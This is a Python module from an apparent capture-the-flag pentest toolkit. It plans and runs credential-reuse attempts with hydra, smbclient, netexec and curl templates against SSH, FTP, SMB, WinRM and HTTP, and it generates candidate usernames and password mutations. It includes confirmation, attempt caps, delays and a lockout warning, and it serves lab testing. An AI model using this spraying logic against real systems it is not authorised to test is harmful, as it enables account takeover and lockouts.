"""Credential-reuse matrix: try discovered credentials against the
challenge target's services, under strict operator control.

Safety contract: explicit confirmation, a hard attempt cap, a minimum
delay between attempts, a lockout warning, results recorded without
storing passwords, and successes linked into the attack graph. Command
templates are shown masked; execution goes through the safe allowlisted
gate where the tool permits it, and other services remain plan-only
templates for the operator to run deliberately.
"""
from __future__ import annotations

import hashlib
import re
import shlex
import time
from datetime import datetime, timezone

from .target import validate_target

SERVICES = {
    "ssh": {"port": 22, "tool": "hydra",
            "template": "hydra -l {user} -p {password} ssh://{target} -t 1 -w 5"},
    "ftp": {"port": 21, "tool": "hydra",
            "template": "hydra -l {user} -p {password} ftp://{target} -t 1 -w 5"},
    "smb": {"port": 445, "tool": "smbclient",
            "template": "smbclient -L //{target} -U '{user}%{password}'"},
    "winrm": {"port": 5985, "tool": "netexec",
              "template": "netexec winrm {target} -u {user} -p {password}"},
    "http": {"port": 80, "tool": "curl",
             "template": "curl -s -o /dev/null -w '%{{http_code}}' "
                         "-u {user}:{password} http://{target}/"},
}
MAX_ATTEMPTS_HARD = 50
MIN_DELAY = 1.0
LOCKOUT_WARNING = (
    "Repeated authentication attempts can lock accounts. Confirm the "
    "lockout policy of the target platform first, keep the attempt "
    "count low, and use this only against the challenge target you "
    "created. One password per user per service is the safe default.")


def _now() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="seconds")


def generate_usernames(names: list[str]) -> list[str]:
    """Derive likely usernames from real names (wordlist profiling)."""
    out: list[str] = []
    for name in names or []:
        parts = [p for p in re.split(r"[^A-Za-z]+", (name or "").lower()) if p]
        if not parts:
            continue
        candidates = [".".join(parts), "".join(parts), parts[0],
                      parts[0][0] + (parts[-1] if len(parts) > 1 else ""),
                      (parts[0] + "." + parts[-1][0]) if len(parts) > 1 else parts[0],
                      "_".join(parts)]
        for candidate in candidates:
            if candidate and candidate not in out:
                out.append(candidate)
    return out


def mutate_words(words: list[str], years: tuple = (2024, 2025, 2026)) -> list[str]:
    """Target-specific password mutations from harvested words."""
    out: list[str] = []
    for word in words or []:
        base = re.sub(r"[^A-Za-z0-9]", "", word or "")
        if len(base) < 3:
            continue
        variants = [base, base.capitalize(), base.upper(), base + "!",
                    base.capitalize() + "!", base + "123",
                    base.capitalize() + "123"]
        variants += [base + str(year) for year in years]
        variants += [base.capitalize() + str(year) + "!" for year in years]
        for variant in variants:
            if variant not in out:
                out.append(variant)
    return out[:500]


def _credential_pairs(store, challenge_id: int) -> list[dict]:
    loot = store.list_loot(challenge_id)
    users = [item for item in loot if item["kind"] == "user"]
    passwords = [item for item in loot if item["kind"] == "password"]
    pairs = []
    for password in passwords:
        # A password labelled with a username pairs with that user first.
        matched = [u for u in users
                   if password["label"] and
                   password["label"].lower() in
                   (u["value"].lower(), u["label"].lower())]
        candidates = matched or users or [None]
        for user in candidates:
            pairs.append({
                "username": user["value"] if user else "administrator",
                "password": password["value"],
                "password_loot_id": password["id"],
            })
    return pairs


def build_plan(store, challenge_id: int, services: list[str] | None = None,
               max_attempts: int = 20, delay_seconds: float = 2.0) -> dict:
    ch = store.require_challenge(challenge_id)
    if not ch["target"]:
        raise ValueError("The challenge has no target. Set the target IP "
                         "or hostname before building a reuse plan.")
    target = validate_target(ch["target"])
    chosen = [s for s in (services or list(SERVICES)) if s in SERVICES]
    if not chosen:
        raise ValueError("Select at least one service: " + ", ".join(SERVICES))
    cap = max(1, min(int(max_attempts or 20), MAX_ATTEMPTS_HARD))
    delay = max(MIN_DELAY, float(delay_seconds or 2.0))
    pairs = _credential_pairs(store, challenge_id)
    if not pairs:
        raise ValueError("No password loot recorded for this challenge. "
                         "Add discovered credentials to the loot store first.")
    attempts = []
    for service in chosen:
        spec = SERVICES[service]
        for pair in pairs:
            if len(attempts) >= cap:
                break
            command = spec["template"].format(
                target=target, user=shlex.quote(pair["username"]),
                password=shlex.quote(pair["password"]))
            attempts.append({
                "service": service,
                "port": spec["port"],
                "target": target,
                "username": pair["username"],
                "password_loot_id": pair["password_loot_id"],
                "password_fingerprint": hashlib.sha256(
                    pair["password"].encode()).hexdigest()[:12],
                "tool": spec["tool"],
                "command": command,
                "display_command": command.replace(
                    pair["password"], "********"),
                "executable_via_gate": spec["tool"] in ("curl", "smbclient"),
            })
        if len(attempts) >= cap:
            break
    return {
        "challenge_id": int(challenge_id),
        "target": target,
        "services": chosen,
        "attempts": attempts,
        "attempt_count": len(attempts),
        "max_attempts": cap,
        "delay_seconds": delay,
        "estimated_seconds": round(len(attempts) * delay, 1),
        "warning": LOCKOUT_WARNING,
        "note": "Passwords are masked in display commands and are never "
                "stored in attempt records. Services whose tool is not "
                "on the safe-gate allowlist remain copy-ready templates.",
    }


def _default_runner(attempt: dict, password: str) -> dict:
    """Execute one attempt through the safe gate where possible."""
    from . import runner as runner_mod
    target, user = attempt["target"], attempt["username"]
    if attempt["service"] == "http":
        argv = ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-u", f"{user}:{password}", f"http://{target}/"]
    elif attempt["service"] == "smb":
        argv = ["smbclient", "-L", f"//{target}", "-U", f"{user}%{password}"]
    else:
        return {"status": "skipped",
                "detail": f"{attempt['tool']} is not on the safe-gate "
                          "allowlist; run the template deliberately."}
    result = runner_mod.run_allowlisted(argv, confirm=True, timeout=30)
    output = result["output"] or ""
    if attempt["service"] == "http":
        code = output.strip()[-3:]
        success = code not in ("401", "403", "000", "")
        return {"status": "success" if success else "failed",
                "detail": f"HTTP status {code or 'none'} for basic auth."}
    success = result["returncode"] == 0 and "NT_STATUS" not in output
    return {"status": "success" if success else "failed",
            "detail": "Share listing succeeded." if success
            else "Authentication rejected or service unreachable."}


def run_plan(store, challenge_id: int, services: list[str] | None = None,
             confirm: bool = False, max_attempts: int = 20,
             delay_seconds: float = 2.0, runner_fn=None,
             sleep_fn=time.sleep) -> dict:
    if not confirm:
        raise ValueError("Credential-reuse attempts require explicit "
                         "confirmation. " + LOCKOUT_WARNING)
    plan = build_plan(store, challenge_id, services=services,
                      max_attempts=max_attempts,
                      delay_seconds=delay_seconds)
    passwords = {item["id"]: item["value"]
                 for item in store.list_loot(challenge_id)
                 if item["kind"] == "password"}
    results = []
    succeeded_services: set[str] = set()
    for index, attempt in enumerate(plan["attempts"]):
        if attempt["service"] in succeeded_services:
            continue  # one success per service is enough
        if index and sleep_fn is not None:
            sleep_fn(plan["delay_seconds"])
        password = passwords.get(attempt["password_loot_id"], "")
        if runner_fn is not None:
            outcome = runner_fn(attempt, password)
        else:
            outcome = _default_runner(attempt, password)
        status = outcome.get("status", "failed")
        if status not in ("success", "failed", "skipped", "error"):
            status = "error"
        detail = str(outcome.get("detail", ""))[:300]
        if password and password in detail:
            detail = detail.replace(password, "********")
        store.conn.execute(
            "INSERT INTO cred_attempts(challenge_id,service,target,username,"
            "password_loot_id,status,detail,created_at) VALUES(?,?,?,?,?,?,?,?)",
            (int(challenge_id), attempt["service"], attempt["target"],
             attempt["username"], attempt["password_loot_id"], status,
             detail, _now()))
        store.conn.commit()
        if status == "success":
            succeeded_services.add(attempt["service"])
        results.append({**{k: attempt[k] for k in
                           ("service", "target", "username",
                            "password_loot_id", "display_command")},
                        "status": status, "detail": detail})
    store.log_event(
        challenge_id, "credential_reuse",
        f"{len(results)} attempt(s); successes on: "
        f"{', '.join(sorted(succeeded_services)) or 'none'}.")
    return {"plan": {k: plan[k] for k in
                     ("target", "services", "max_attempts", "delay_seconds",
                      "warning")},
            "results": results,
            "successes": sorted(succeeded_services)}


def list_attempts(store, challenge_id: int) -> list[dict]:
    rows = store.conn.execute(
        "SELECT id,challenge_id,service,target,username,password_loot_id,"
        "status,detail,created_at FROM cred_attempts WHERE challenge_id=? "
        "ORDER BY id", (int(challenge_id),)).fetchall()
    return [dict(row) for row in rows]
